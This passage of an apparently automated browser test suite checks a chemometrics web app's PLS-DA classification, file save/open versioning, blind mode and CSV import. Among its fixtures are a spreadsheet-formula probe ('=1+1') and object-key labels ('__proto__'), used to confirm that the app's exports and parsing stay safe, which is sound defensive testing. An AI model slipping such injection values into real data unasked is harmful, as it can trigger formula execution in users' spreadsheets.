      ["done", 4, true],
    );
    const [rankFile] = await Promise.all([fx.waitForEvent("download"), fx.locator("#grid-download").tap()]);
    const rankLines = readFileSync(await rankFile.path(), "utf8").trim().split("\n");
    check(
      "compare: a unit that a spreadsheet would take for a formula gets the apostrophe in the leaderboard file; negative numbers stay numbers",
      [rankLines.length, rankLines.slice(1).every((line) => line.endsWith(",'=1+1")), rankLines.some((line) => /,-\d/.test(line)), rankLines.some((line) => /,'-/.test(line))],
      [21, true, true, false],
    );
    // A study whose first fit fails (a flat spectrum with SNV): the preprocessing controls still work.
    const flatCsv2 = rankCsv.split("\n").map((line, i) => (i === 3 ? [...line.split(",").slice(0, 2), ...Array(30).fill("0.5")].join(",") : line)).join("\n");
    await fx.setInputFiles("#spectra-open", { name: "flat2.csv", mimeType: "text/csv", buffer: Buffer.from(flatCsv2) });
    await fx.waitForFunction(() => /could not be fitted/.test(document.getElementById("error").textContent) && !document.getElementById("error").hidden, null, { timeout: 30000 });
    await idle(fx);
    await fx.evaluate(() => document.getElementById("pre-scatter").dispatchEvent(new Event("change", { bubbles: true }))); // the same chain again
    await fx.waitForTimeout(100);
    await fx.selectOption("#pre-scatter", "none");
    await idle(fx);
    check("a study whose first fit failed: choosing the same chain again changes nothing, and another chain is fitted", [await fx.isVisible("#error"), (await fx.textContent("#tile-rmsecv")) !== "–"], [false, true]);
    await fixContext.close();
  }

  // A phone: the figures stack, nothing but the table scrolls sideways.
  for (const [name, device, colorScheme] of [["a phone, light", "iPhone 13 Mini", "light"], ["an iPad upright, dark", "iPad (gen 7)", "dark"]]) {
    const narrow = await browser.newContext({ ...devices[device], colorScheme });
    const np = await narrow.newPage();
    np.on("pageerror", (error) => errors.push(`compare ${name}: ${error.message}`));
    await ready(np, `${origin}/?lv=vandervoet`);
    await np.locator("#checks-panel > summary").tap();
    await np.waitForFunction(() => globalThis.patworksModelChecks);
    await runCheck(np, "#grid-run");
    check(`compare on ${name}: no horizontal page scroll; the curves are drawn`, await np.evaluate(() => {
      const drawn = (id) => { const c = document.getElementById(id); return c.width > 0 && c.getContext("2d").getImageData(0, 0, c.width, c.height).data.some((v) => v !== 0); };
      return [document.documentElement.scrollWidth <= innerWidth, drawn("chart-grid-pls"), drawn("chart-grid-pcr")];
    }), [true, true, true]);
    await narrow.close();
  }
}

// ---------------------------------------------------------------- classification (PLS-DA)
// Classes from thresholds on beer's extract (the README recipe's low,
// medium, high) and from a CSV class column, and from a reference table of
// instrument files: the page's numbers equal patworks.js's crossValidate and
// plsda() fits; LV by the library's rule; blind mode hides the test classes
// and logs the model (m:plsda and its classes in the key); Save / Open
// round-trips (version 4) and a page from before classification refuses the
// file; links; the regression-only cards hide; the iPad layout holds.
{
  const { execFileSync } = await import("node:child_process");
  const { mkdtempSync, rmSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const cdContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const cd = await cdContext.newPage();
  cd.on("pageerror", (error) => errors.push(`classes: ${error.message}`));
  cd.on("console", (message) => message.type() === "error" && errors.push(`classes: ${message.text()}`));
  const settled = async (target = cd) => {
    await target.waitForFunction(() => globalThis.patworksPage && !document.body.dataset.busy && document.getElementById("app").classList.contains("class-mode") === (globalThis.patworksPage.state().model === "plsda"));
    await idle(target);
  };
  const open = async (url, target = cd) => {
    await target.goto(url);
    await target.waitForFunction(() => globalThis.patworksPage && (document.getElementById("tile-rmsecv").textContent !== "–" || document.getElementById("ctile-cv-ba").textContent !== "–"));
    await settled(target);
  };
  const view = (target = cd) => target.evaluate(() => globalThis.patworksPage.classes());
  // The same analysis through patworks.js, in the page: crossValidate of a plsda() pipeline with every count, a fit with the page's count.
  const api = (target, { csv = null, from, to, cuts = null, max, k, pre = "snv" }) =>
    target.evaluate(
      async ({ csv, from, to, cuts, max, k, pre }) => {
        const pw = await import(new URL("patworks.js", location.href).href);
        await pw.load();
        let data = (csv === null ? await pw.datasets.load("beer") : pw.datasets.fromCSV(csv)).window(from, to);
        if (cuts) {
          const names = { 1: ["low", "high"], 2: ["low", "medium", "high"], 3: ["low", "medium-low", "medium-high", "high"] }[cuts.length];
          data = pw.datasets.withClasses(data, (row) => names[cuts.filter((cut) => row.reference >= cut).length]);
        }
        const steps = pre === "snv" ? [pw.snv()] : [pw.msc(), pw.savgol({ window: 15, polyOrder: 2, derivative: 1 })];
        const cal = data.role("calibration");
        const test = data.role("test");
        const cv = await pw.crossValidate(pw.pipeline(...steps, pw.plsda({ components: max })), cal, { method: "venetian", folds: 5 });
        const fitted = await pw.pipeline(...steps, pw.plsda({ components: k })).fit(cal);
        const scored = await pw.evaluate(test, await fitted.predict(test));
        fitted.dispose();
        return {
          best: cv.bestComponents,
          cv: { accuracy: Array.from(cv.curve.accuracy), balancedAccuracy: Array.from(cv.curve.balancedAccuracy), mcc: Array.from(cv.curve.mcc) },
          calibration: cv.outOfFold[k - 1],
          test: scored.rows.map((row) => row.predicted),
          testTruth: scored.rows.map((row) => row.reference),
          testMetrics: { accuracy: scored.accuracy, balancedAccuracy: scored.balancedAccuracy, mcc: scored.mcc },
          confusion: scored.confusion.map((row, i) => [scored.classes[i], ...row]),
        };
      },
      { csv, from, to, cuts, max, k, pre },
    );
  // A confusion matrix as rows [true class, counts...], classes in sorted order (pw.evaluate's).
  const sorted = (confusion) => {
    const order = confusion.classes.map((c, i) => [c, i]).sort((a, b) => (a[0] < b[0] ? -1 : 1));
    return order.map(([c, i]) => [c, ...order.map(([, j]) => confusion.counts[i][j])]);
  };
  const runHere = async (target = cd) => {
    if (!(await target.evaluate(() => document.getElementById("code-panel").open))) await target.locator("#code-panel summary").tap();
    await target.locator("#code-run").tap();
    await target.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent), null, { timeout: 60000 });
    return target.textContent("#code-status");
  };
  const exported = async (target, kind) => {
    if (!(await target.evaluate(() => document.getElementById("export-panel").open))) await target.locator("#export-panel summary").tap();
    const [file] = await Promise.all([target.waitForEvent("download"), target.locator(`button[data-export="${kind}"]`).tap()]);
    return { name: file.suggestedFilename(), text: await readFile(await file.path(), "utf8") };
  };
  const saveFile = async (target = cd) => {
    const [file] = await Promise.all([target.waitForEvent("download"), target.locator("#analysis-save").tap()]);
    return JSON.parse(await readFile(await file.path(), "utf8"));
  };
  const openFile = async (target, name, json) => {
    await target.setInputFiles("#analysis-open", { name, mimeType: "application/json", buffer: Buffer.from(JSON.stringify(json)) });
    await target.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), name, { timeout: 60000 });
    await settled(target);
    return target.textContent("#file-status");
  };
  const visible = (target, selector) => target.evaluate((sel) => [...document.querySelectorAll(sel)].map((el) => el.offsetParent !== null), selector);

  // 1. Beer, thresholds typed on the page (the README recipe: SNV, 1100–1328 nm, low < 10.6 ≤ medium < 11.5 ≤ high).
  await open(`${origin}/?from=1100&to=1328`);
  check("classes: the Model list offers PLS and PCR only until there are classes", await cd.evaluate(() => [...document.getElementById("model").options].map((o) => o.value)), ["pls", "pcr"]);
  await cd.selectOption("#class-source", "cut");
  await settled();
  await cd.locator("#class-cuts").fill("10.6, 11.5");
  await cd.locator("#class-cuts").press("Enter");
  await cd.locator("#class-cuts").blur();
  await settled();
  let v = await view();
  check(
    "classes: thresholds on the page make a PLS-DA model of three classes (the Model list now offers PLS-DA)",
    [v?.definition, v?.order, await cd.inputValue("#model"), await cd.evaluate(() => [...document.getElementById("model").options].map((o) => o.value)), /3 classes of original extract \(% Plato\), calibration beers: low < 10\.6 \(\d+\), medium 10\.6–11\.5 \(\d+\), high ≥ 11\.5 \(\d+\)/.test(await cd.textContent("#class-hint"))],
    ["cut:10.6,11.5", ["low", "medium", "high"], "plsda", ["pls", "pcr", "plsda"], true],
  );
  let ref = await api(cd, { from: 1100, to: 1328, cuts: [10.6, 11.5], max: v.maxComponents, k: v.lv });
  check(
    "classes: the CV curves (accuracy, balanced accuracy, MCC over 1–10 LV), the LV chosen, every out-of-fold class equal pw.crossValidate",
    [v.cv, v.best, v.lv, v.calibration],
    [ref.cv, ref.best, ref.best, ref.calibration],
  );
  check(
    "classes: the test classes, accuracy, balanced accuracy, MCC and confusion matrix equal a plsda() fit and pw.evaluate (the recipe's 0.700, 0.667, 0.599)",
    [v.test, v.testTruth, v.testMetrics, sorted(v.testConfusion), [v.testMetrics.accuracy, v.testMetrics.balancedAccuracy, v.testMetrics.mcc].map((x) => x.toFixed(3))],
    [ref.test, ref.testTruth, ref.testMetrics, ref.confusion, ["0.700", "0.667", "0.599"]],
  );
  check(
    "classes: the tiles show the chosen count and the metrics to 3 decimals",
    v.tiles,
    { "ctile-lv": String(v.lv), "ctile-cv-ba": ref.cv.balancedAccuracy[v.lv - 1].toFixed(3), "ctile-cv-acc": ref.cv.accuracy[v.lv - 1].toFixed(3), "ctile-test-ba": "0.667", "ctile-test-acc": "0.700" },
  );
  check(
    "classes: the CV confusion matrix counts every calibration beer once, true classes in rows",
    [v.cvConfusion.classes, v.cvConfusion.counts.flat().reduce((a, b) => a + b, 0), v.cvConfusion.counts.map((row, i) => row[i]).reduce((a, b) => a + b, 0) / 40],
    [["low", "medium", "high"], 40, ref.cv.accuracy[v.lv - 1]],
  );
  check(
    "classes: the regression-only parts hide (tiles, RMSE, predicted, residuals, outliers, coefficients, Sample diagnostics, Model checks); the classification parts and the note show",
    [
      await visible(cd, "#tile-rmsecv, #chart-rmse, #chart-predicted, #chart-residuals, #chart-outliers, #chart-coef, #diagnostics-panel, #checks-panel"),
      await visible(cd, "#ctile-cv-ba, #chart-class-cv, #chart-class-scores, #class-confusion-cv, #class-report-cv, #class-confusion-test, #class-note, #chart-scores"),
      /The page does not show them for PLS-DA/.test(await cd.textContent("#class-note")),
    ],
    [[false, false, false, false, false, false, false, false], [true, true, true, true, true, true, true, true], true],
  );
  check(
    "classes: the Model checks and Sample diagnostics cards get no model to score (no regression numbers on class codes)",
    await cd.evaluate(() => [document.getElementById("checks-model").textContent, globalThis.patworksPage.numbers()]),
    ["", null],
  );
  // Tapping the CV curve uses that many LV.
  await cd.locator("#chart-class-cv").scrollIntoViewIfNeeded();
  const at3 = await cd.evaluate(() => globalThis.patworksPage.point("classCv", null, 3));
  await cd.touchscreen.tap(at3.x, at3.y);
  await settled();
  v = await view();
  ref = await api(cd, { from: 1100, to: 1328, cuts: [10.6, 11.5], max: v.maxComponents, k: 3 });
  check("classes: tapping the CV curve at 3 uses 3 LV (by hand), its classes equal a 3-component plsda()", [v.lv, await cd.inputValue("#lv"), v.calibration, v.test], [3, "3", ref.calibration, ref.test]);
  check("classes: Run it here makes the same calls and agrees (every class, the curves, the LV rule)", /^Same results: 420 class predictions \(cross-validation with 1–10 LV, 20 test\), 0 different; .*the library chooses \d+ LV, as the page\./.test(await runHere()), true);
  const code = await cd.textContent("#code");
  const recipe = JSON.parse(await cd.textContent("#recipe"));
  check(
    "classes: the code labels the classes with withClasses and the cut points, cross-validates plsda() over 1–10 LV and fixes k = 3; the recipe records plsda and the class definition",
    [/pw\.datasets\.withClasses\(unlabelled, \(row\) => names\[cuts\.filter/.test(code), /const cuts = \[10\.6,11\.5\];/.test(code), /pw\.plsda\(\{ components: 10, scale: false, algorithm: 1 \}\)/.test(code), /const k = 3; \/\/ chosen by hand/.test(code), recipe.classDefinition?.token, JSON.stringify(recipe).includes('"plsda"')],
    [true, true, true, true, "cut:10.6,11.5", true],
  );
  const predictions = await exported(cd, "predictions");
  const [header, firstRow] = predictions.text.split("\n");
  check(
    "classes: Export Predictions keeps the regression columns first (empty where they mean nothing) and appends true_class, predicted_class, correct",
    [predictions.name.includes("-plsda-3lv-"), header, firstRow.split(",").slice(0, 7).join(","), firstRow.split(",").slice(-3).join(",") === ["low", ref.calibration[0], ref.calibration[0] === "low" ? "1" : "0"].join(",")],
    [
      true,
      "id,role,source_row,fold,measured_pct_plato,predicted_pct_plato,prediction,residual_pct_plato,share_of_test_sse,excluded,exclusion_reason,t2,t2_limit,t2_beyond,q,q_limit,q_beyond,true_class,predicted_class,correct",
      "C1,calibration,1,1,4.23,,cross-validation",
      true,
    ],
  );
  const refusedExport = await cd.evaluate(() => {
    document.querySelector('button[data-export="outliers"]').click();
    return document.getElementById("export-status").textContent;
  });
  check("classes: the outlier and coefficient exports are hidden for PLS-DA and say why if reached", [await visible(cd, 'button[data-export="outliers"], button[data-export="coefficients"], #export-sample-diagnostics'), /Not for PLS-DA/.test(refusedExport)], [[false, false, false], true]);
  // Invalid cut points are refused on the spot, without a refit.
  const keyBefore = await cd.evaluate(() => globalThis.patworksPage.state().classes);
  await cd.locator("#class-cuts").fill("11.5, 10.6");
  await cd.locator("#class-cuts").press("Enter");
  check(
    "classes: cut points out of order are refused (marked invalid, said why), the model stays",
    [await cd.getAttribute("#class-cuts", "aria-invalid"), /in increasing order/.test(await cd.textContent("#class-hint")), await cd.evaluate(() => globalThis.patworksPage.state().classes)],
    ["true", true, keyBefore],
  );
  await cd.locator("#class-cuts").fill("10,6");
  await cd.locator("#class-cuts").press("Enter");
  check("classes: a decimal comma (10,6) is refused with a hint, not read as two cut points", [/decimals with a point/.test(await cd.textContent("#class-hint")), await cd.evaluate(() => globalThis.patworksPage.state().classes)], [true, keyBefore]);
  await cd.locator("#class-cuts").fill("10.6, 11.5");
  await cd.locator("#class-cuts").blur();
  await settled();
  // Accessibility: the report's classes are row headers, the tables have captions, the matrix's columns name the classes as its rows do.
  check(
    "classes: report rows are headed by their class, the tables have captions, the matrix's column headers match its row headers; legends name test, excluded and centroid markers",
    await cd.evaluate(() => {
      const matrix = document.getElementById("class-confusion-cv");
      const cols = [...matrix.querySelectorAll("thead th")].slice(1).map((th) => th.textContent);
      const rows = [...matrix.querySelectorAll("tbody th[scope=row]")].map((th) => th.textContent);
      const report = document.getElementById("class-report-cv");
      return [
        JSON.stringify(cols) === JSON.stringify(rows),
        report.querySelectorAll("tbody th[scope=row]").length,
        Boolean(report.caption?.textContent && matrix.caption?.textContent),
        /Calibration \(filled\).*Test \(hollow\).*class centroid/.test(document.getElementById("class-legend").textContent),
        document.querySelectorAll("#class-legend svg").length >= 4,
        /coloured and shaped by true class/.test(document.getElementById("chart-scores").getAttribute("aria-label")),
      ];
    }),
    [true, 3, true, true, true, true],
  );
  // The Classes select always shows the model's classes.
  const sourceAndModel = () => cd.evaluate(() => [document.getElementById("class-source").value, globalThis.patworksPage.state().model]);
  await cd.selectOption("#class-source", "none");
  await settled();
  const afterNone = await sourceAndModel();
  await cd.selectOption("#model", "plsda");
  await settled();
  const afterPlsda = await sourceAndModel();
  await cd.selectOption("#model", "pcr");
  await settled();
  const afterPcr = await sourceAndModel();
  await cd.selectOption("#class-source", "cut");
  await settled();
  const backToCut = [...(await sourceAndModel()), await cd.evaluate(() => globalThis.patworksPage.state().classes)];
  check(
    "classes: the Classes select follows the model (None for PLS and PCR, Thresholds for PLS-DA) and switches to PLS-DA from it, keeping the cut points",
    [afterNone, afterPlsda, afterPcr, backToCut],
    [["none", "pls"], ["cut", "plsda"], ["none", "pcr"], ["cut", "plsda", "cut:10.6,11.5"]],
  );

  // 2. Save and open: version 4, every class prediction matches; a later version and unusable classes are refused.
  const plsdaFile = await saveFile();
  check(
    "classes: a saved PLS-DA analysis is version 4 with the model, the classes and the class predictions",
    [plsdaFile.version, plsdaFile.requires, plsdaFile.settings.model, plsdaFile.settings.classes, plsdaFile.settings.numComponents, plsdaFile.results.outOfFoldClasses.length, plsdaFile.results.testClasses.length, typeof plsdaFile.results.testBalancedAccuracy],
    [4, ["classes"], "plsda", "cut:10.6,11.5", 3, 40, 20, "number"],
  );
  const fresh = await (await browser.newContext({ ...devices["iPad (gen 7)"] })).newPage();
  fresh.on("pageerror", (error) => errors.push(`classes open: ${error.message}`));
  await open(`${origin}/?lv=4`, fresh);
  // Version 4 is a container of optional fields: a version 4 file without classes is a regression analysis.
  const regressionV4 = { ...(await saveFile(fresh)), version: 4, requires: ["later-preprocessing"] };
  check("classes: a version 4 file without classes opens as regression, every prediction matching", [/all 60 saved predictions match/.test(await openFile(fresh, "regression-v4.json", regressionV4)), await fresh.evaluate(() => globalThis.patworksPage.state().model)], [true, "pls"]);
  const openedText = await openFile(fresh, "plsda.json", plsdaFile);
  check(
    "classes: opening it on a fresh page restores PLS-DA, the classes and the window, and every class prediction matches",
    [/all 60 saved class predictions match/.test(openedText), await fresh.evaluate(() => [globalThis.patworksPage.state().model, globalThis.patworksPage.state().classes, globalThis.patworksPage.state().from]), (await view(fresh)).lv],
    [true, ["plsda", "cut:10.6,11.5", 1100], 3],
  );
  const noClasses = structuredClone(plsdaFile);
  delete noClasses.settings.classes;
  // From version 4 on a model this page cannot fit refuses the file: PLS-DA without its classes is not opened.
  check("classes: a PLS-DA file without its classes is refused (nothing changes)", /was not opened: this page cannot read its classes/.test(await openFile(fresh, "no-classes.json", noClasses)), true);
  check("classes: a file of version 5 is refused", /^v5\.json was saved by a newer version of this page \(format 5\)\. /.test(await openFile(fresh, "v5.json", { ...plsdaFile, version: 5 })), true);
  // PLS-DA or classes in a file of version 1 to 3 (no requires): not a file this page wrote, refused.
  const { requires: _plsdaRequires, ...asV3 } = { ...plsdaFile, version: 3 };
  check(
    "classes: a PLS-DA file marked version 3 (without requires) is refused, and the model on screen (the PLS-DA opened above) stays",
    [/not a saved analysis of a version this page reads: PLS-DA and classes are saved as version 4/.test(await openFile(fresh, "plsda-v3.json", asV3)), await fresh.evaluate(() => [globalThis.patworksPage.state().model, globalThis.patworksPage.state().classes])],
    [true, ["plsda", "cut:10.6,11.5"]],
  );
  await fresh.context().close();
  // A page from before classification (the main line's parent of the commit that added it) refuses the file.
  let oldDir = null;
  try {
    // The full id of the commit that added PLS-DA to the page; the page before it is its parent.
    const added = execFileSync("git", ["log", "--format=%H", "-S", 'plsda: "PLS-DA"', "--reverse", "--", "web/app.js"], { cwd: root, encoding: "utf8" }).trim().split("\n")[0];
    if (/^[0-9a-f]{40}$/.test(added)) {
      const parent = execFileSync("git", ["rev-parse", "--verify", `${added}^`], { cwd: root, encoding: "utf8" }).trim();
      oldDir = mkdtempSync(join(tmpdir(), "patworks-old-"));
      execFileSync("sh", ["-c", `git archive ${parent} web | tar -x -C "${oldDir}"`], { cwd: root });
    }
  } catch {
    if (oldDir) rmSync(oldDir, { recursive: true, force: true });
    oldDir = null;
  }
  if (oldDir) {
    const oldServer = createServer(async (request, response) => {
      const path = normalize(decodeURIComponent(new URL(request.url, "http://x").pathname));
      try {
        response.writeHead(200, { "content-type": types[extname(path)] ?? types[".html"] }).end(await readFile(join(oldDir, "web", path === "/" ? "index.html" : path)));
      } catch {
        response.writeHead(404).end();
      }
    });
    await new Promise((resolve) => oldServer.listen(0, "127.0.0.1", resolve));
    const oldOrigin = `http://127.0.0.1:${oldServer.address().port}`;
    const old = await (await browser.newContext({ ...devices["iPad (gen 7) landscape"], serviceWorkers: "block" })).newPage();
    await old.goto(`${oldOrigin}/?lv=4`);
    await old.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(old);
    await old.setInputFiles("#analysis-open", { name: "plsda.json", mimeType: "application/json", buffer: Buffer.from(JSON.stringify(plsdaFile)) });
    await old.waitForFunction(() => document.getElementById("file-status").textContent.includes("plsda.json"));
    check("classes: a page from before classification refuses a PLS-DA file (version 4) instead of fitting PLS", /plsda\.json is not a saved analysis of a version this page reads/.test(await old.textContent("#file-status")), true);
    await old.goto(`${oldOrigin}/?model=plsda&classes=cut:10.6,11.5&lv=4`);
    await old.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(old);
    check("classes: that page ignores a PLS-DA link's model (it cannot refuse a link) and fits PLS, as documented", await old.evaluate(() => globalThis.patworksPage.state().model), "pls");
    await old.context().close();
    oldServer.close();
    rmSync(oldDir, { recursive: true, force: true });
  } else if (process.env.CI) {
    check("classes: the page before classification is in the git history (CI needs fetch-depth: 0)", false, true);
  } else {
    console.log("note classes: no git history here, the old-page refusal was not checked");
  }

  // 3. Blind: a link opens PLS-DA blind; the test classes stay hidden; Lock logs the model with its classes.
  const blindPage = await (await browser.newContext({ ...devices["iPad (gen 7) landscape"] })).newPage();
  blindPage.on("pageerror", (error) => errors.push(`classes blind: ${error.message}`));
  await open(`${origin}/?blind=1&model=plsda&classes=${encodeURIComponent("cut:10.6,11.5")}&from=1100&to=1328`, blindPage);
  v = await view(blindPage);
  const hiddenText = await blindPage.evaluate(() => [document.getElementById("class-confusion-test").textContent, document.getElementById("class-report-test").textContent, document.getElementById("ctile-test-ba").textContent, document.getElementById("ctile-test-acc").textContent]);
  const blindCsv = await exported(blindPage, "predictions");
  const testRows = blindCsv.text.trim().split("\n").filter((line) => line.startsWith("T"));
  const blindFile = await saveFile(blindPage);
  check(
    "classes blind: a link opens PLS-DA blind; test classes, metrics, confusion matrix and report are hidden; predicted classes show; nothing is logged",
    [v.definition, v.testTruth, v.testMetrics, v.testConfusion, hiddenText, /hidden/.test(v.shownTestTable), v.test.length, (await blindPage.evaluate(() => globalThis.patworksPage.state())).exposures.length],
    ["cut:10.6,11.5", null, null, null, ["", "", "hidden", "hidden"], true, 20, 0],
  );
  check(
    "classes blind: the predictions file leaves every test true class, correct and measured value empty; a saved file has no test metrics",
    [testRows.length, testRows.every((line) => { const cells = line.split(","); return cells[4] === "" && cells[17] === "" && cells[18] !== "" && cells[19] === ""; }), "testAccuracy" in blindFile.results, "testBalancedAccuracy" in blindFile.results, blindFile.results.testClasses.length],
    [20, true, false, false, 20],
  );
  check("classes blind: Run it here agrees and shows no test result", /^Same results: .*\(test results hidden: blind\)\./.test(await runHere(blindPage)), true);
  await blindPage.locator("#reveal").tap();
  await settled(blindPage);
  const exposures = (await blindPage.evaluate(() => globalThis.patworksPage.state())).exposures;
  check(
    "classes blind: Lock shows the test classes and logs the model, its key ending m:plsda|c:cut:10.6,11.5",
    [exposures.length, exposures[0]?.how, /\|m:plsda\|c:cut:10\.6,11\.5$/.test(exposures[0]?.key), /PLS-DA with 1 LV, classes original extract cut at 10\.6, 11\.5 % Plato \(low, medium, high\)/.test(exposures[0]?.model), (await view(blindPage)).testTruth?.length],
    [1, "locked", true, true, 20],
  );
  // Another class definition is another model: seeing it is logged too.
  await blindPage.locator("#class-cuts").fill("11");
  await blindPage.locator("#class-cuts").blur();
  await settled(blindPage);
  const after = (await blindPage.evaluate(() => globalThis.patworksPage.state())).exposures;
  check("classes blind: other thresholds are another model, logged when its test results are seen", [after.length, /c:cut:11$/.test(after[1]?.key), after[1]?.how], [2, true, "seen after locking"]);
  // Back to regression: the default model and its key are as before.
  await blindPage.selectOption("#class-source", "none");
  await settled(blindPage);
  check("classes: None goes back to PLS, the regression parts show again", [await blindPage.evaluate(() => globalThis.patworksPage.state().model), await visible(blindPage, "#tile-rmsecv, #ctile-cv-ba"), /^snv\|1100\|1328\|venetian\|5\|\|\d+$/.test((await blindPage.evaluate(() => globalThis.patworksPage.state())).exposures.at(-1).key)], ["pls", [true, false], true]);
  await blindPage.context().close();
  // A PLS-DA link without classes is PLS on beer (there is nothing to classify by).
  await open(`${origin}/?model=plsda&lv=4`);
  check("classes: a PLS-DA link without classes opens PLS (Appendix A2, 4 LV)", [await cd.evaluate(() => globalThis.patworksPage.state().model), await cd.textContent("#tile-rmsep")], ["pls", "0.792"]);
  // An undefined MCC (a constant out-of-fold prediction) is NaN on the page and in the API: Run it here agrees.
  await open(`${origin}/?pre=autoscale&from=1900&to=2198&model=plsda&classes=${encodeURIComponent("cut:15")}`);
  check("classes: with an undefined CV MCC (NaN, as PATworks), Run it here still finds the same results", [(await view()).cv.mcc.some((v) => v === null || Number.isNaN(v)), /^Same results: /.test(await runHere())], [true, true]);
  await open(`${origin}/?lv=4`); // SNV again for what follows

  // 4. A CSV of spectra with class labels alone (no numeric response): PLS-DA only, numbers as the API's.
  const beerJson = JSON.parse(readFileSync(join(web, "data/beer.json"), "utf8"));
  const names = (y) => (y < 10.6 ? "lager" : y < 11.5 ? "pilsner" : "strong");
  const lines = [
    ["id", "role", "class", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", names(beerJson.calibration.y[i]), ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", names(beerJson.test.y[i]), ...row].join(",")),
  ];
  const classCsv = lines.join("\n") + "\n";
  await cd.setInputFiles("#spectra-open", { name: "beer-styles.csv", mimeType: "text/csv", buffer: Buffer.from(classCsv) });
  await cd.waitForFunction(() => document.getElementById("file-status").textContent.includes("beer-styles.csv"));
  await settled();
  v = await view();
  check(
    "classes CSV: class labels alone open as PLS-DA from the column; PLS and PCR are not available; the status says so",
    [v?.definition, await cd.evaluate(() => [...document.getElementById("model").options].map((o) => `${o.value}${o.disabled ? " (off)" : ""}`)), await cd.evaluate(() => [...document.getElementById("class-source").options].map((o) => o.value)), /class labels in "class" \(no numeric response: PLS-DA\)/.test(await cd.textContent("#file-status")), v?.order],
    ["column", ["pls (off)", "pcr (off)", "plsda"], ["column"], true, ["lager", "pilsner", "strong"]],
  );
  ref = await api(cd, { csv: classCsv, from: 400, to: 2250, max: v.maxComponents, k: v.lv });
  check("classes CSV: curves, LV, every CV and test class and the test metrics equal the API's", [v.cv, v.best, v.calibration, v.test, v.testMetrics], [ref.cv, ref.best, ref.calibration, ref.test, ref.testMetrics]);
  await cd.selectOption("#pre-scatter", "msc");
  await cd.selectOption("#pre-filter", "sg1");
  await settled();
  v = await view();
  ref = await api(cd, { csv: classCsv, from: 400, to: 2250, max: v.maxComponents, k: v.lv, pre: "msc>sg" });
  check("classes CSV: with MSC refitted in every fold and a 1st derivative, still the API's numbers", [await cd.evaluate(() => globalThis.patworksPage.state().preprocess), v.cv, v.best, v.test], ["msc>sg(15,2,1)", ref.cv, ref.best, ref.test]);
  check("classes CSV: Run it here agrees (the class column is read with the data)", [/^Same results: /.test(await runHere()), /Classes: the class column "class" \(read with the data: data\.classes\)/.test(await cd.textContent("#code"))], [true, true]);
  // Excluding a calibration sample: it is classified as a new sample.
  if (!(await cd.evaluate(() => document.getElementById("curation-form-panel").open))) await cd.locator("#curation-form-panel summary").tap();
  await cd.selectOption("#exclude-id", "C5");
  await cd.locator("#exclude-id-button").tap();
  await cd.waitForFunction(() => globalThis.patworksPage.classes()?.excluded[4] === 1);
  await settled();
  v = await view();
  check("classes CSV: an excluded sample leaves the CV and gets a class as a new sample", [v.excluded[4], v.cvConfusion.counts.flat().reduce((a, b) => a + b, 0), typeof v.calibration[4]], [1, 39, "string"]);

  // Class labels that read like non-finite numbers ("Infinity") or like object keys stay labels in Run it here's results.
  for (const [a, b] of [["Infinity", "x"], ["__proto__", "constructor"]]) {
    const oddCsv = [
      ["id", "role", "class", ...beerJson.axis].join(","),
      ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", beerJson.calibration.y[i] < 11 ? a : b, ...row].join(",")),
      ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", beerJson.test.y[i] < 11 ? a : b, ...row].join(",")),
    ].join("\n") + "\n";
    await cd.setInputFiles("#spectra-open", { name: `odd-${b}.csv`, mimeType: "text/csv", buffer: Buffer.from(oddCsv) });
    await cd.waitForFunction((n) => document.getElementById("file-status").textContent.includes(n), `odd-${b}.csv`);
    await settled();
    check(`classes CSV: labels "${a}" and "${b}" stay text: the page's classes and Run it here agree`, [(await view())?.order, /^Same results: .* 0 different/.test(await runHere())], [[a, b].sort((x, y) => (x < y ? -1 : 1)), true]);
  }

  // Badly written numbers are not class labels; a blank class label beside a response leaves a regression study, saying why.
  const percentCsv = [
    ["id", "role", "extract", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", `${beerJson.calibration.y[i]}%`, ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", `${beerJson.test.y[i]}%`, ...row].join(",")),
  ].join("\n") + "\n";
  await cd.setInputFiles("#spectra-open", { name: "percent.csv", mimeType: "text/csv", buffer: Buffer.from(percentCsv) });
  await cd.waitForFunction(() => document.getElementById("file-status").textContent.includes("percent.csv"));
  check("classes CSV: a response written as 12.5% is refused (INVALID_NUMBER, with the hint for class labels), not read as classes", /^percent\.csv was not opened\. INVALID_NUMBER: .*is not a number\. If the column holds class labels, head it "class"/.test(await cd.textContent("#file-status")), true);
  const blankCsv = [
    ["id", "role", "category", "original extract (% Plato)", ...beerJson.axis].join(","),
    ...beerJson.calibration.X.map((row, i) => [`C${i + 1}`, "calibration", i === 4 ? "" : names(beerJson.calibration.y[i]), beerJson.calibration.y[i], ...row].join(",")),
    ...beerJson.test.X.map((row, i) => [`T${i + 1}`, "test", names(beerJson.test.y[i]), beerJson.test.y[i], ...row].join(",")),
  ].join("\n") + "\n";
  await cd.setInputFiles("#spectra-open", { name: "blank-category.csv", mimeType: "text/csv", buffer: Buffer.from(blankCsv) });
  await cd.waitForFunction(() => document.getElementById("file-status").textContent.includes("blank-category.csv"));
  await settled();
  check(
    "classes CSV: a blank category cell beside a response opens as regression; the class column is listed as unusable and the line says why",
    await cd.evaluate(() => [
      globalThis.patworksPage.state().model,
      document.getElementById("tile-rmsecv").textContent !== "–",
      [...document.getElementById("class-source").options].map((o) => `${o.value}${o.disabled ? " (off)" : ""}`),
      /The class column "category" cannot be used: line 6 of column "category" has no class label/.test(document.getElementById("class-hint").textContent),
    ]),
    ["pls", true, ["none", "column (off)", "cut"], true],
  );

  // Thresholds on instrument files (JCAMP-DX and a table of moisture): the code shown runs, here and in the script cell.
  await cd.setInputFiles("#spectra-open", fixtures.jcamp);
